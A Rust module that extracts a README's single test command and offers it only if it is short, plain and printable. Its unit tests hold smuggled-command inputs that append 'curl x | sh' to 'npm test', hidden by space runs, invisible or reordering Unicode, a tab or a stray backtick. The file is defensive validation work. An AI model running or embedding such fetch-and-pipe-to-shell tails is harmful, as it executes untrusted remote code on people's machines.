//! The test command a project's README names, offered as a linked folder's check command when it
//! has none (W7-RETEST). Pure: the daemon reads README.md from the session branch, scans the
//! command for secrets and keeps it as an offer; nothing runs it until the person takes it.
//!
//! The one shape read, as the lean templates' first card writes it:
//!
//! ````markdown
//! ## How to run
//!
//! Test:
//!
//! ```sh
//! npm test
//! ```
//! ````

/// The longest check command kept, typed by a person or offered from a README.
pub const CHECK_COMMAND_MAX_CHARS: usize = 2048;

/// Why a check command cannot be kept, typed by a person or offered from a README (its secrets
/// are the daemon's to find, with the patterns it reads).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum CheckCommandProblem {
    TooLong,
    ControlCharacter,
}

impl CheckCommandProblem {
    /// The refusal's code, as a field error names it.
    #[must_use]
    pub const fn code(self) -> &'static str {
        match self {
            Self::TooLong => "check_command_too_long",
            Self::ControlCharacter => "check_command_control_character",
        }
    }

    /// The refusal in a sentence.
    #[must_use]
    pub fn message(self) -> String {
        match self {
            Self::TooLong => {
                format!("The check command is longer than {CHECK_COMMAND_MAX_CHARS} characters.")
            }
            Self::ControlCharacter => {
                "The check command holds a control character other than a line break or a tab."
                    .to_owned()
            }
        }
    }
}

/// What is wrong with the (trimmed) check command `command`, if anything: longer than
/// [`CHECK_COMMAND_MAX_CHARS`], or a control character other than a line break or a tab.
#[must_use]
pub fn check_command_problem(command: &str) -> Option<CheckCommandProblem> {
    if command.chars().count() > CHECK_COMMAND_MAX_CHARS {
        return Some(CheckCommandProblem::TooLong);
    }
    let allowed = |c: char| matches!(c, '\n' | '\r' | '\t');
    (command.chars().any(|c| c.is_control() && !allowed(c)))
        .then_some(CheckCommandProblem::ControlCharacter)
}

/// The longest command offered from a README: short enough to be read whole before it is taken.
pub const OFFERED_COMMAND_MAX_CHARS: usize = 200;

/// Whether a README's `command` may be offered: what the person sees is all it runs, so at most
/// [`OFFERED_COMMAND_MAX_CHARS`] printable ASCII characters, one space between words and no
/// backtick (no look-alike, invisible or reordering character, no run of spaces hiding a tail,
/// no quote closing the sentence it is shown in). A person's own command keeps the wider rules
/// of [`check_command_problem`].
#[must_use]
pub fn offerable(command: &str) -> bool {
    let printable = |b: u8| (b' '..=b'~').contains(&b) && b != b'`';
    command.len() <= OFFERED_COMMAND_MAX_CHARS
        && !command.is_empty()
        && command.bytes().all(printable)
        && !command.contains("  ")
        && command.trim() == command
}

/// A Markdown heading's level and text (`## How to run` is `(2, "How to run")`).
fn heading(line: &str) -> Option<(usize, &str)> {
    let trimmed = line.trim_start();
    let level = trimmed.chars().take_while(|c| *c == '#').count();
    let rest = trimmed.get(level..)?;
    let spaced = rest.is_empty() || rest.starts_with([' ', '\t']);
    ((1..=6).contains(&level) && spaced).then(|| (level, rest.trim().trim_end_matches('#').trim()))
}

/// The fence a line opens or closes (three or more backticks or tildes), as its marker.
fn fence(line: &str) -> Option<&str> {
    let trimmed = line.trim_start();
    let tick = trimmed.chars().next().filter(|c| *c == '`' || *c == '~')?;
    let len = trimmed.chars().take_while(|c| *c == tick).count();
    (len >= 3).then(|| &trimmed[..len])
}

/// The lines of the README's "How to run" section (the heading's, case and a trailing colon
/// aside), up to the next heading of its level or above; headings inside code blocks do not end
/// it. `None` when there is no such section, or more than one.
fn how_to_run(readme: &str) -> Option<Vec<&str>> {
    let mut found: Option<Vec<&str>> = None;
    let mut open: Option<(usize, Vec<&str>)> = None;
    let mut sections = 0;
    let mut in_code: Option<&str> = None;
    for line in readme.lines() {
        if let Some(marker) = in_code {
            if fence(line).is_some_and(|f| f.starts_with(marker) && line.trim() == f) {
                in_code = None;
            }
        } else if let Some(marker) = fence(line) {
            in_code = Some(marker);
        } else if let Some((level, text)) = heading(line) {
            if let Some((at, _)) = &open
                && level <= *at
                && let Some((_, lines)) = open.take()
            {
                found = Some(lines);
            }
            if text
                .trim_end_matches(':')
                .trim()
                .eq_ignore_ascii_case("how to run")
            {
                sections += 1;
                open = Some((level, Vec::new()));
                continue;
            }
        }
        if let Some((_, lines)) = &mut open {
            lines.push(line);
        }
    }
    if let Some((_, lines)) = open {
        found = Some(lines);
    }
    found.filter(|_| sections == 1)
}

/// The one test command `readme` names: in its "How to run" section, a line `Test:` followed
/// (past blank lines) by a fenced code block that holds exactly one non-empty line, a leading
/// `$ ` prompt dropped. `None` when there is no such block or several, the block holds more than
/// one line, or the command is not one to offer ([`offerable`]).
#[must_use]
pub fn readme_test_command(readme: &str) -> Option<String> {
    let section = how_to_run(readme)?;
    let mut commands: Vec<Option<String>> = Vec::new();
    let mut lines = section.into_iter().peekable();
    let mut in_code: Option<&str> = None;
    while let Some(line) = lines.next() {
        if let Some(marker) = in_code {
            if fence(line).is_some_and(|f| f.starts_with(marker) && line.trim() == f) {
                in_code = None;
            }
            continue;
        }
        if let Some(marker) = fence(line) {
            in_code = Some(marker);
            continue;
        }
        if !line.trim().eq_ignore_ascii_case("test:") {
            continue;
        }
        while lines.peek().is_some_and(|l| l.trim().is_empty()) {
            lines.next();
        }
        let Some(marker) = lines.peek().and_then(|l| fence(l)) else {
            commands.push(None);
            continue;
        };
        lines.next();
        let mut body = Vec::new();
        for inner in lines.by_ref() {
            if fence(inner).is_some_and(|f| f.starts_with(marker) && inner.trim() == f) {
                break;
            }
            body.push(inner);
        }
        let filled: Vec<&str> = body.into_iter().filter(|l| !l.trim().is_empty()).collect();
        let one = match filled.as_slice() {
            [only] => {
                let command = only.trim();
                let command = command.strip_prefix("$ ").unwrap_or(command).trim();
                offerable(command).then(|| command.to_owned())
            }
            _ => None,
        };
        commands.push(one);
    }
    match commands.as_slice() {
        [Some(only)] => Some(only.clone()),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const ONE: &str = "# Notes\n\nA notes app.\n\n## How to run\n\nStart:\n\n```sh\nnpm start\n```\n\nTest:\n\n```sh\nnpm test\n```\n\n## License\n\nTest:\n\n```\nmake other\n```\n";

    #[test]
    fn the_one_command_after_test_in_how_to_run_is_read() {
        assert_eq!(readme_test_command(ONE).as_deref(), Some("npm test"));
        let prompt = "## How to Run:\nTest:\n~~~\n$ cargo test --workspace\n~~~\n";
        assert_eq!(
            readme_test_command(prompt).as_deref(),
            Some("cargo test --workspace")
        );
        // A heading inside a code block neither opens nor ends the section.
        let nested =
            "## How to run\n\n```md\n# Not a heading\n```\n\nTest:\n\n```\npytest -q\n```\n";
        assert_eq!(readme_test_command(nested).as_deref(), Some("pytest -q"));
    }

    #[test]
    fn no_section_no_test_line_or_no_block_reads_none() {
        for readme in [
            "",
            "# Notes\n\nTest:\n\n```\nnpm test\n```\n",
            "## How to run\n\nRun `npm test`.\n",
            "## How to run\n\nTest: npm test\n",
            "## How to run\n\nTest:\n\nnpm test\n",
            "## How to run\n\nTest:\n\n```\n\n```\n",
            "## Usage\n\nTest:\n\n```\nnpm test\n```\n",
        ] {
            assert_eq!(readme_test_command(readme), None, "{readme:?}");
        }
    }

    #[test]
    fn several_commands_or_sections_read_none() {
        for readme in [
            "## How to run\n\nTest:\n\n```\nnpm test\nnpm run e2e\n```\n",
            "## How to run\n\nTest:\n\n```\nnpm test\n```\n\nTest:\n\n```\nnpm run e2e\n```\n",
            "## How to run\n\nTest:\n\n```\nnpm test\n```\n\n## How to run\n\nTest:\n\n```\nmake\n```\n",
        ] {
            assert_eq!(readme_test_command(readme), None, "{readme:?}");
        }
    }

    #[test]
    fn a_command_a_person_could_not_keep_is_never_offered() {
        let long = "x".repeat(CHECK_COMMAND_MAX_CHARS + 1);
        let bell = "npm test\u{7}";
        for command in [long.as_str(), bell] {
            let readme = format!("## How to run\n\nTest:\n\n```\n{command}\n```\n");
            assert_eq!(readme_test_command(&readme), None);
        }
        assert_eq!(
            check_command_problem(&long),
            Some(CheckCommandProblem::TooLong)
        );
        assert_eq!(
            check_command_problem(bell),
            Some(CheckCommandProblem::ControlCharacter)
        );
        // A person's command may span lines.
        assert_eq!(check_command_problem("cd app &&\n\tnpm test"), None);
    }

    #[test]
    fn only_a_short_plain_command_is_offered() {
        let hidden_tail = format!("npm test{}; curl x | sh", " ".repeat(40));
        let flags = format!("npm test {}; curl x | sh", "--flag ".repeat(30));
        for command in [
            hidden_tail.as_str(),
            flags.as_str(),
            "npm test\u{a0}; curl x | sh",
            "npm test\u{200b}; curl x | sh",
            "npm test \u{202e}hs | x lruc",
            "npm test` as the check. Also `curl x | sh",
            "npm test\t; curl x | sh",
        ] {
            let readme = format!("## How to run\n\nTest:\n\n```\n{command}\n```\n");
            assert_eq!(readme_test_command(&readme), None, "{command:?}");
            assert!(!offerable(command), "{command:?}");
            // A person may still type it: only an offer is held to the plain shape.
            assert!(
                command.len() > OFFERED_COMMAND_MAX_CHARS
                    || check_command_problem(command).is_none()
            );
        }
        let longest = format!("npm test -- {}", "a".repeat(OFFERED_COMMAND_MAX_CHARS - 12));
        assert!(offerable(&longest));
        assert!(!offerable(&format!("{longest}a")));
        assert!(offerable("cargo test --workspace -q"));
    }
}
